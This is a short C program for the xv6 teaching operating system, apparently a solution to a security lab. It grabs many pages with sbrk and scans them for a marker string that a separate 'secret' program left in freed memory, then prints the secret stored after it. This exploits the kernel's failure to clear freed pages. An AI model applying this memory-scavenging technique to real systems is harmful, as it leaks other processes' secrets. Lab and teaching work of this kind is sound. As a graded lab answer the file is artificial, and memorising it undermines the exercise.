#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

#define NPAGES 256

int
main(int argc, char *argv[])
{
  char *base;
  char *p;
  char *end;
  char marker[] = "This may help.";

  // kfree() uses a LIFO free list.  Allocate several pages so that pages
  // recently released by secret are mapped into this process.
  base = sbrk(NPAGES * PGSIZE);
  if(base == (char*)-1){
    printf("attack: sbrk failed\n");
    exit(1);
  }

  end = base + NPAGES * PGSIZE;
  for(p = base + 128 * PGSIZE; p + 16 < end; p++){
    if(memcmp(p, marker, sizeof(marker) - 1) == 0){
      // secret stored its argument 16 bytes after the marker.
      printf("%s\n", p+16);
      // printf("attack: secret found at 0x%lx\n", p - base);
      // for(int i = 0; i < 100; i++){
      //   printf("%c", *(p + i));
      // }
      // printf("\n");
      exit(0);
    }
  }

  printf("attack: secret not found\n");
  exit(1);
}
